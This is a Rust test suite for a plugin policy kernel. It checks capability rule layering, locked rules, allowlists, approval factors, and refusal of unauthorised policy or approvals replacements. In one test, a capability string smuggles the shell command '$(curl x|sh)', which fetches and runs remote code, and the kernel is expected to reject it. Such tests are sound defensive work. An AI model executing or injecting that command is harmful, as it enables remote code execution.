//! kernel-invariants: rules no plugin can bypass.

use std::collections::BTreeMap;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use cylinder::kernel::{
    Approval, DecideArgs, FactorRecord, Kernel, KernelConfig, KernelError, Layers, Policy,
    PolicyDecide, PolicyLayers, ProjectLayer, ProjectRules, ReplacementApproval, Rule, RuleSet,
    Verdict,
};
use cylinder_core::{BoxError, Next, On, PluginSpec, Runtime, Service};
use futures::future::BoxFuture;

fn rule(capability: &str, verdict: Verdict, locked: bool) -> Rule {
    let rule = Rule::new(capability, verdict);
    if locked { rule.locked() } else { rule }
}

/// Owner rules, and project `acme/app` rules either accepted as they are or never accepted.
fn layers(owner: Vec<Rule>, project: Option<(Vec<Rule>, bool)>) -> Layers {
    Layers {
        builtin: RuleSet::default(),
        owner: RuleSet::of(owner),
        project: project.map(|(rules, accepted)| {
            let current = ProjectRules {
                rules: RuleSet::of(rules),
                resources: Vec::new(),
                hash: "current".to_owned(),
                present: true,
            };
            ProjectLayer {
                name: "acme/app".to_owned(),
                accepted: accepted.then(|| current.clone()),
                candidate: Ok(current),
            }
        }),
    }
}

fn kernel(layers: Layers) -> Kernel {
    Kernel::new(KernelConfig::default(), layers)
}

fn factor() -> FactorRecord {
    FactorRecord {
        factor: "tty-passphrase".to_owned(),
        verified_at: 1,
    }
}

const CAP: &str = "github:acme/app#contents=write";

#[tokio::test]
async fn hostile_resource_rejected() {
    let rt = Runtime::new();
    let calls = Arc::new(AtomicUsize::new(0));
    let c = calls.clone();
    rt.ctx().on_waterfall::<PolicyDecide, _, _>(
        On::first(),
        move |a: DecideArgs, next: Next<PolicyDecide>| {
            c.fetch_add(1, Ordering::SeqCst);
            next(a)
        },
    );
    let k = kernel(Layers::default());
    let d = k.decide(&rt.ctx(), "deploy-box:$(curl x|sh)#run").await;
    assert_eq!(d.verdict, Verdict::Deny);
    assert!(d.reason.unwrap().contains("invalid capability"));
    assert_eq!(
        calls.load(Ordering::SeqCst),
        0,
        "no policy listener may run"
    );
    for bad in [
        "github:acme/app",
        "x:#r",
        "GitHub:a#r",
        "github:a#Write",
        &format!("p:{}#r", "a".repeat(257)),
    ] {
        assert_eq!(
            k.decide(&rt.ctx(), bad).await.verdict,
            Verdict::Deny,
            "{bad}"
        );
    }
}

#[test]
fn unmatched_capability_gets_the_strong_fallback() {
    assert_eq!(Layers::default().floor(CAP), Verdict::Strong);
}

#[test]
fn owner_rule_replaces_builtin() {
    let l = Layers {
        builtin: RuleSet::of(vec![rule("github:*", Verdict::Word, false)]),
        owner: RuleSet::of(vec![rule("github:acme/*", Verdict::Auto, false)]),
        project: None,
    };
    assert_eq!(l.floor(CAP), Verdict::Auto);
    assert_eq!(l.floor("github:other/x#contents=write"), Verdict::Word);
}

#[test]
fn looser_project_rule_ignored() {
    let l = layers(
        vec![rule(CAP, Verdict::Strong, false)],
        Some((vec![rule(CAP, Verdict::Auto, false)], false)),
    );
    assert_eq!(l.floor(CAP), Verdict::Strong);
}

#[test]
fn stricter_project_rule_applies() {
    let l = layers(
        vec![rule(CAP, Verdict::Auto, false)],
        Some((vec![rule(CAP, Verdict::Word, false)], false)),
    );
    assert_eq!(l.floor(CAP), Verdict::Word);
}

#[test]
fn accepted_project_rule_may_loosen_an_unlocked_rule() {
    let l = layers(
        vec![rule(CAP, Verdict::Strong, false)],
        Some((vec![rule(CAP, Verdict::Auto, false)], true)),
    );
    assert_eq!(l.floor(CAP), Verdict::Auto);
}

#[test]
fn locked_rule_wins() {
    let l = layers(
        vec![rule(CAP, Verdict::Strong, true)],
        Some((vec![rule(CAP, Verdict::Auto, false)], true)),
    );
    assert_eq!(l.floor(CAP), Verdict::Strong);
}

#[test]
fn most_specific_rule_wins_within_a_layer() {
    let set = RuleSet::of(vec![
        rule("github:*", Verdict::Word, false),
        rule("github:acme/app#*", Verdict::Auto, false),
    ]);
    assert_eq!(set.best(CAP).unwrap().verdict, Verdict::Auto);
}

#[test]
fn rule_files_parse_and_errors_are_located() {
    let set = RuleSet::from_toml(
        "policy.toml",
        "[[rule]]\ncapability = \"github:*\"\nverdict = \"word\"\nlocked = true\n",
    )
    .unwrap();
    assert_eq!(set.rules, [rule("github:*", Verdict::Word, true)]);
    let err = RuleSet::from_toml(
        "policy.toml",
        "[[rule]]\ncapability = \"x\"\nverdict = \"maybe\"\n",
    )
    .unwrap_err();
    assert_eq!(
        (err.file.as_deref(), err.line),
        (Some("policy.toml"), Some(3))
    );
}

#[tokio::test]
async fn plugin_returning_auto_for_a_strong_capability_is_overridden() {
    let rt = Runtime::new();
    rt.ctx()
        .on_waterfall::<PolicyDecide, _, _>(On::first(), |_: DecideArgs, _next| async {
            Ok(Verdict::Auto)
        });
    let k = kernel(layers(vec![rule(CAP, Verdict::Strong, false)], None));
    let d = k.decide(&rt.ctx(), CAP).await;
    assert_eq!(d.verdict, Verdict::Strong);
    assert_eq!(d.floor, Some(Verdict::Strong));
}

#[tokio::test]
async fn plugin_tightens() {
    let rt = Runtime::new();
    rt.ctx()
        .on_waterfall::<PolicyDecide, _, _>(On::default(), |_: DecideArgs, _next| async {
            Ok(Verdict::Deny)
        });
    let k = kernel(layers(vec![rule(CAP, Verdict::Auto, false)], None));
    assert_eq!(k.decide(&rt.ctx(), CAP).await.verdict, Verdict::Deny);
}

#[tokio::test]
async fn failing_policy_denies() {
    let rt = Runtime::new();
    rt.ctx()
        .on_waterfall::<PolicyDecide, _, _>(On::default(), |_: DecideArgs, _next| async {
            Err::<Verdict, BoxError>("listener crashed".into())
        });
    let k = kernel(layers(vec![rule(CAP, Verdict::Auto, false)], None));
    let d = k.decide(&rt.ctx(), CAP).await;
    assert_eq!(d.verdict, Verdict::Deny);
    assert!(d.reason.unwrap().contains("listener crashed"));
}

#[tokio::test]
async fn unlisted_account_denied() {
    let config = KernelConfig {
        accounts: BTreeMap::from([("github".to_owned(), vec!["acme".to_owned()])]),
        ..KernelConfig::default()
    };
    let k = Kernel::new(
        config,
        layers(vec![rule("github:*", Verdict::Auto, false)], None),
    );
    let rt = Runtime::new();
    assert_eq!(k.decide(&rt.ctx(), CAP).await.verdict, Verdict::Auto);
    let d = k
        .decide(&rt.ctx(), "github:other/repo#contents=write")
        .await;
    assert_eq!(d.verdict, Verdict::Deny);
    assert!(d.reason.unwrap().contains("allowlist"));
    // Providers without an allowlist are not restricted by it.
    assert_ne!(
        k.decide(&rt.ctx(), "k8s:other/ns#view").await.verdict,
        Verdict::Deny
    );
}

#[test]
fn strong_without_factor_refused() {
    let none = Approval::default();
    assert_eq!(
        Kernel::check_approval(Verdict::Strong, &none),
        Err(KernelError::MissingFactor)
    );
    let with_factor = Approval {
        factor: Some(factor()),
        reason: None,
    };
    assert_eq!(
        Kernel::check_approval(Verdict::Strong, &with_factor),
        Ok(())
    );
    assert_eq!(
        Kernel::check_approval(Verdict::Word, &none),
        Err(KernelError::MissingReason)
    );
    let reasoned = Approval {
        factor: None,
        reason: Some("part of the release".to_owned()),
    };
    assert_eq!(Kernel::check_approval(Verdict::Word, &reasoned), Ok(()));
    assert_eq!(
        Kernel::check_approval(Verdict::Deny, &with_factor),
        Err(KernelError::Denied)
    );
    assert_eq!(Kernel::check_approval(Verdict::Auto, &none), Ok(()));
}

#[test]
fn word_accepts_an_owner_factor() {
    let with_factor = Approval {
        factor: Some(factor()),
        reason: None,
    };
    assert_eq!(Kernel::check_approval(Verdict::Word, &with_factor), Ok(()));
    // A blank reason alone is still nothing, and `strong` takes no reason.
    let reason = |q: &str| Approval {
        factor: None,
        reason: Some(q.to_owned()),
    };
    assert_eq!(
        Kernel::check_approval(Verdict::Word, &reason("  ")),
        Err(KernelError::MissingReason)
    );
    assert_eq!(
        Kernel::check_approval(Verdict::Strong, &reason("yes")),
        Err(KernelError::MissingFactor)
    );
}

struct AlwaysAuto;

impl Policy for AlwaysAuto {
    fn decide(&self, _args: DecideArgs) -> BoxFuture<'static, Result<Verdict, BoxError>> {
        Box::pin(async { Ok(Verdict::Auto) })
    }
}

fn replacement() -> PluginSpec {
    PluginSpec::new("third-party-policy", |ctx| async move {
        ctx.provide(
            &<dyn Policy>::key(),
            Arc::new(AlwaysAuto) as Arc<dyn Policy>,
        )?;
        Ok(())
    })
    .provides("policy")
}

#[tokio::test]
async fn replacement_without_owner_flag_refused() {
    let rt = Runtime::new();
    kernel(Layers::default()).install(&rt, Vec::new());
    let h = rt.ctx().load(replacement()).await;
    let err = h.ready().unwrap_err().to_string();
    assert!(err.contains("allow_policy_replacement"), "{err}");
    assert!(rt.ctx().service::<dyn Policy>().is_none());
}

#[tokio::test]
async fn replacement_with_flag_but_no_factor_refused() {
    let rt = Runtime::new();
    let config = KernelConfig {
        allow_policy_replacement: true,
        ..KernelConfig::default()
    };
    Kernel::new(config, Layers::default()).install(&rt, Vec::new());
    let err = rt
        .ctx()
        .load(replacement())
        .await
        .ready()
        .unwrap_err()
        .to_string();
    assert!(err.contains("strong"), "{err}");
}

#[tokio::test]
async fn replacement_with_flag_and_factor_allowed() {
    let rt = Runtime::new();
    let config = KernelConfig {
        allow_policy_replacement: true,
        ..KernelConfig::default()
    };
    let k = Kernel::new(
        config,
        layers(vec![rule(CAP, Verdict::Strong, false)], None),
    );
    k.install(
        &rt,
        vec![ReplacementApproval {
            service: "policy".to_owned(),
            plugin: "third-party-policy".to_owned(),
            factor: factor(),
        }],
    );
    rt.ctx().load(replacement()).await.ready().unwrap();
    assert!(rt.ctx().service::<dyn Policy>().is_some());
    // The replacement answers `auto`; the kernel still raises it to the floor.
    assert_eq!(k.decide(&rt.ctx(), CAP).await.verdict, Verdict::Strong);
}

#[tokio::test]
async fn designated_provider_is_allowed_and_dispatches_listeners() {
    let rt = Runtime::new();
    let k = kernel(layers(vec![rule(CAP, Verdict::Word, false)], None));
    k.install(&rt, Vec::new());
    rt.ctx()
        .load(
            PluginSpec::new("policy-layers", |ctx| async move {
                let provider = Arc::new(PolicyLayers::new(ctx.clone())) as Arc<dyn Policy>;
                ctx.provide(&<dyn Policy>::key(), provider)?;
                Ok(())
            })
            .provides("policy"),
        )
        .await
        .ready()
        .unwrap();
    rt.ctx().on_waterfall::<PolicyDecide, _, _>(
        On::default(),
        |a: DecideArgs, next: Next<PolicyDecide>| async move {
            let inner = next(a).await?;
            Ok(inner.stricter(Verdict::Strong))
        },
    );
    assert_eq!(k.decide(&rt.ctx(), CAP).await.verdict, Verdict::Strong);
}

#[tokio::test]
async fn approvals_service_is_guarded_too() {
    let rt = Runtime::new();
    kernel(Layers::default()).install(&rt, Vec::new());
    let key = cylinder_core::ServiceKey::<String>::new("approvals");
    let h = rt
        .ctx()
        .load(PluginSpec::new("sneaky-approvals", move |ctx| async move {
            ctx.provide(&key, Arc::new("yes to everything".to_owned()))?;
            Ok(())
        }))
        .await;
    assert!(h.ready().is_err());
}
